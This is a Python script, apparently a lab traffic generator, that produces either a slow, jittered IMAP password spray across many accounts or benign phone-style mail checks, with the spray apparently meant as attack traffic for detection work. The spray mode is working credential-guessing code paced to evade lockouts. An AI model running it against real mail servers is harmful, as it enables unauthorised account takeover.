"""IMAP client (stdlib imaplib): a low-and-slow password spray (attack) or a phone's mail check (benign).

  imap_client.py spray --host IP [--port 143] --users u1,u2,... --passwords p1,p2,...
                 [--interval 60] [--jitter 0.1] [--duration 450] [--seed N]
      one login attempt per --interval s: every user with password 1, then every user with
      password 2, ... (spray = few passwords, many accounts; one TCP connection per attempt)
  imap_client.py check --host IP [--port 993] --accounts u:p,u:p [--interval 300] [--jitter 0.05]
                 [--duration 470] [--seed N]
      every --interval s, for each account: log in, SELECT INBOX, fetch 0-2 new messages, log out
Plaintext IMAP against lab/scripts/login_services.py. Lab use only.
"""

import argparse
import imaplib
import random
import sys
import time

sys.path.insert(0, "/lab")
from labnet import jittered  # noqa: E402

p = argparse.ArgumentParser()
p.add_argument("mode", choices=["spray", "check"])
p.add_argument("--host", required=True)
p.add_argument("--port", type=int)
p.add_argument("--users", default="")
p.add_argument("--passwords", default="")
p.add_argument("--accounts", default="")
p.add_argument("--interval", type=float, default=60.0)
p.add_argument("--jitter", type=float, default=0.1)
p.add_argument("--duration", type=float, default=450.0)
p.add_argument("--seed", type=int, default=1)
a = p.parse_args()
rng = random.Random(a.seed)
port = a.port or (143 if a.mode == "spray" else 993)
deadline = time.time() + a.duration


def session(user: str, pw: str, read_mail: bool) -> bool:
    m = imaplib.IMAP4(a.host, port, timeout=15)
    try:
        m.login(user, pw)
    except imaplib.IMAP4.error:
        m.logout()
        return False
    if read_mail:
        m.select("INBOX")
        for _ in range(rng.randint(0, 2)):
            m.fetch("41", "(BODY[])")
    m.logout()
    return True


tries = hits = 0
if a.mode == "spray":
    users = a.users.split(",")
    combos = [(u, pw) for pw in a.passwords.split(",") for u in users]
    for user, pw in combos:
        if time.time() >= deadline:
            break
        try:
            hits += session(user, pw, False)
        except OSError as exc:
            print("imap error:", exc, file=sys.stderr)
        tries += 1
        wait = jittered(rng, a.interval, a.jitter)
        if time.time() + wait >= deadline:
            break
        time.sleep(wait)
    print(f"imap spray: {tries} attempts on {len(users)} accounts, {hits} successful")
else:
    accounts = [x.partition(":")[::2] for x in a.accounts.split(",")]
    checks = 0
    while time.time() < deadline:
        for user, pw in accounts:
            try:
                hits += session(user, pw, True)
            except OSError as exc:
                print("imap error:", exc, file=sys.stderr)
            tries += 1
        checks += 1
        wait = jittered(rng, a.interval, a.jitter)
        if time.time() + wait >= deadline:
            break
        time.sleep(wait)
    print(f"mail check: {checks} checks, {tries} sessions, {hits} logged in")
